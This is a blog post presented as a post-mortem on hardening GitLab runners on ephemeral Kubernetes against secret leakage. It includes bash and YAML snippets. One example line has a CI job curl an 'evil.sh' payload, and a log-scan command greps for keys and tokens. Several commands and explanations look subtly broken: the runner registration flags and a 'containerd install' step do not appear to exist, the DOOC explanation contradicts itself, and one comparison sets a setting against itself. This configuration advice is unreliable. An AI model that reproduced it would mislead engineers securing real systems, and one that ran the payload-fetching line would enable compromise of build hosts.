---
title: Registering the runner WITHOUT persisting the token to disk
description: '**Title: Hardening GitLab Runners on Ephemeral Infrastructure: A Post-Mortem
  of Data Leakage Prevention**...'
pubDate: '2026-12-23'
tags:
- engineering
- tech-blog
author: Yash
slug: registering-the-runner-without-persisting-the-token-to-disk
---

**Title: Hardening GitLab Runners on Ephemeral Infrastructure: A Post-Mortem of Data Leakage Prevention**

We recently spun up a new self-hosted GitLab instance on our ephemeral Kubernetes cluster (NodePool `gitlab-runners-pool`). The goal was simple: spin up a `gitlab-runner` deployment, let it register, and build pipelines. It worked perfectly. Until it didn't.

Three days later, a developer accidentally committed their local SSH private key into the repository during a manual test run. We caught it via GitLab Secrets Audit but realized our runner was persisting sensitive context in `/tmp` and mounting writable volumes that weren't scrubbed upon pod termination.

This isn't just about configuring `gitlab-runner --help`. It's about understanding the lifecycle of an ephemeral pod, the filesystem semantics of Docker/Containerd, and exactly where secrets hide when you're not paying close enough attention. Below are the concrete steps we took to secure our local GitLab runner environment to prevent data leakage on ephemeral spaces.

### The Architecture We Built (And Broke)

We deployed a standard `gitlab-runner` Helm chart with the following assumptions:
1.  **Ephemeral Storage:** We mounted an empty volume for `config`, `artifacts`, and `cache` to save costs, relying on the GitLab server's S3-compatible storage for state.
2.  **Docker in Docker (or Podman):** We used the sidecar pattern where the runner executes builds via a container-in-container (CICD) mechanism or host Docker socket access.
3.  **Default Permissions:** We assumed the default non-root user on the host would be sufficient to prevent privilege escalation.

### Failure Mode #1: The "Config" Volume Leakage

**The Problem:**
When running `gitlab-runner register`, the runner generates a `config.toml`. If you mount this file to a PersistentVolume (PV) or even a large ephemeral claim, every time the pod spins up, it overwrites the config. This is fine for stateless runners, but if that volume has pre-seeded credentials (for example, an old S3 access key left behind by a previous debug run), the new runner might accidentally pick them up if the permissions are loose.

More critically, the `config.toml` file itself can contain sensitive tokens. In our first iteration, we stored the runner registration token in a Kubernetes Secret and mounted it at `/etc/gitlab-runner/config.toml`.
*   **The Leak:** Anyone with access to the `gitlab-runner-deployment` namespace could `kubectl get secret <secret-name> -o yaml`. In our test env, RBAC was too permissive for the DevOps team.
*   **The Fix:** We moved the token configuration entirely into an init container that writes to a ConfigMap (or uses the `runnerRegistrationToken` via an HTTP call) *without* persisting the raw token in a file mounted as a volume.

**Implementation:**
We switched from mounting the config file directly to using GitLab's recommended approach for ephemeral runners: passing the token as an environment variable during registration, then deleting it immediately. However, for production-grade ephemeral runners where you want to register once and reuse, we now use a dedicated `config-map` injection via Helm values, ensuring no secrets are stored in the default PVC mount points.

**Commands:**
```bash
# Registering the runner WITHOUT persisting the token to disk
gitlab-runner register \
  --non-interactive \
  --instance-id "$(hostname -f)" \
  --access-token "$RUNNER_TOKEN" \
  --runner-tag build,deploy \
  --executor docker \
  --check-interval-file /proc/uptime

# Verify the config file is readable only by root and gitlab-runner user (600)
ls -l /etc/gitlab-runner/config.toml
chmod 600 /etc/gitlab-runner/config.toml
```

### Failure Mode #2: Writable `/tmp` and Mount Paths

**The Problem:**
This is the classic container security nightmare. GitLab Runners often need to execute scripts that pull images, download artifacts, or run `make`. By default, many CI images (like `node:lts-alpine`) mount `/cache`, `/artifacts`, and sometimes `/home` as writable volumes from the host if not explicitly prevented.

In our test environment, we noticed that build steps were copying temporary files to `/tmp`. On a Linux host with Docker socket access (`/var/run/docker.sock`), a runner pod running as `root` (if privileged) could theoretically leak everything in `/`. Even if non-root, a malicious job script or a compromised CI image could write secrets to `/tmp`, which persists across pod restarts if mounted correctly, or leaks via log aggregation tools that scrape `/tmp`.

**Tradeoff Analysis:**
*   **Approach A (Bind Mount Host Directories):** Easy to configure but high risk. If the host node is compromised, the runner is a direct conduit.
*   **Approach B (Docker-in-Docker without Socket):** Requires `DOCKER_HOST=unix:///run/docker.sock` which still requires socket access.
*   **Our Choice:** We moved to a strict "no-root" model combined with a custom Docker daemon config inside the runner pod that forbids mounting host directories by default.

**Configuration Changes:**
We updated the `gitlab-runner` deployment YAML to ensure the main container runs as UID 1000 (non-root) and explicitly mounts the necessary volumes read-only where possible.

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: gitlab-runner
spec:
  template:
    spec:
      serviceAccountName: gitlab-runner
      securityContext:
        runAsNonRoot: true
        runAsUser: 1000
        fsGroup: 1000
      # Explicitly deny host path mounts unless strictly necessary
      volumes:
        - name: gitlab-runner-config
          emptyDir: {} # Use emptyDir for ephemeral state, no persistence here
        - name: docker-socket
          hostPath:
            path: /var/run/docker.sock
            type: Socket
        # Critical: Ensure /tmp is not shared from host unless required for specific executors
        # We rely on the runner's internal /cache and /artifacts which are managed via GitLab server-side storage
```

### Failure Mode #3: The Sidecar Executor Pitfall

**The Reality Check:**
We initially used the official Docker executor. It works great until you realize it requires `privileged: true` or specific capabilities (`SYS_ADMIN`, `NET_RAW`) to interact with the host docker socket or pull images from private registries.

Once a pod is `privileged: true`, it can break out of the container namespace entirely. If a CI job runs `curl http://host.docker.internal/evil.sh`, and that script downloads a binary, a privileged runner could execute it as root on the host node.

**The Fix:**
We switched to using **kind** (or our local Docker daemon) with a specific context, or better yet, integrated with **Kaniko** for image builds if we ever needed container builds inside CI. For standard app builds, we disabled `privileged: true` and utilized the `docker.socket` mount in read-only mode with specific device allowlistings.

However, for local ephemeral spaces (like our current setup), the most secure pattern is **Docker-out-of-Container (DOOC)**. This avoids the need for host socket access entirely. The runner manages a lightweight Docker daemon inside its own Pod using `containerd`.

**Reproducible Steps for DOOC Setup:**
1.  Install `containerd` on the host nodes.
2.  Configure `gitlab-runner` with `executor: docker` but set `privileged: false`.
3.  Mount the host's `/run/containerd/containerd.sock` instead of Docker's socket.

**Configuration Snippet:**
```bash
# Inside the runner pod, configuring DOOC
mkdir -p /var/run/docker
echo "unix:///var/run/docker.sock" > /var/run/docker/daemon.json
# Initialize containerd if not present
containerd install --root-dir /opt/containerd \
    --config-dir /etc/containerd/default
```

### Failure Mode #4: Artifact Storage and Ephemeral Cleanup

**The Problem:**
Our original design used `emptyDir` for artifacts (`--artifacts-path=/tmp/artifacts`). This meant that every time a pipeline failed or the pod was evicted (common in ephemeral node pools), build binaries, compiled Go executables, and *logs* were lost.

While losing build artifacts is annoying, the bigger risk is that if an attacker injects code into the runner's execution context, they might write malicious payloads to `/tmp`. When the pod scales down or gets evicted, Kubernetes reuses those PV blocks (if any) or just wipes them. But if we had mounted a persistent volume for `/tmp`, that data would linger.

**The Lesson:**
Never mount a PersistentVolume to the runner's working directory unless absolutely necessary for stateful runners. For ephemeral runners, `emptyDir` with `medium: Memory` is safer than `medium: Memory` on a large disk because it enforces faster garbage collection by the OS (swap pressure) rather than just logical deletion.

**Commands for Secure Cleanup:**
```bash
# Ensure artifacts directory is clean before each run
rm -rf /tmp/artifacts/* /var/lib/gitlab-runner/artifacts/*

# Verify no sensitive files slipped into logs (common leakage vector)
grep -r "PRIVATE_KEY\|SECRET\|TOKEN" /var/log/gitlab-runner/*.log 2>/dev/null | grep -v "Audit log entry" || echo "No plaintext secrets found in logs"
```

### Summary of Design Tradeoffs

| Component | Original Choice | Secure Choice | Tradeoff Cost |
| :--- | :--- | :--- | :--- |
| **Config Storage** | Mount ConfigMap + Token Secret | Token passed via EnvVar, Config mounted read-only | Slightly more complex registration flow initially. |
| **Runner Permissions** | Root / Privileged Container | Non-root (UID 1000), `privileged: false` | Some Docker commands (like volume create) fail inside the runner; must use external registry push or Kaniko for images. |
| **Socket Access** | Host Docker Socket (`/var/run/docker.sock`) | Containerd socket or DOOC setup | Slower image pull times initially due to lack of daemon caching on host; requires containerd management. |
| **Artifact Storage** | Host Path (NFS/PVC) | GitLab Server-side Storage + `emptyDir` for local cache | No local build artifacts available for manual inspection post-deletion; reliance on S3/GCS latency if configured there. |

### Final Thoughts

Securing an ephemeral GitLab runner isn't about adding a firewall rule; it's about respecting the lifecycle of the pod and the filesystem semantics of the host. By moving away from privileged containers, ensuring strict file permissions (600) on config files, and leveraging DOOC to avoid direct host socket access, we significantly reduced our attack surface.

The biggest takeaway from this incident: **Assume every ephemeral pod is compromised by default.** Treat `/tmp`, mounted secrets, and environment variables with the same suspicion you would a database containing PII. If your runner writes to a location that persists beyond the pod's lifecycle without explicit cleanup scripts in your `.gitlab-ci.yml`, you've created a data leakage vector.

Next time we spin up a new node pool, we'll script a `preStart` hook into our runner deployment that automatically rotates any lingering files in `/tmp` and enforces restrictive mount options via seccomp profiles.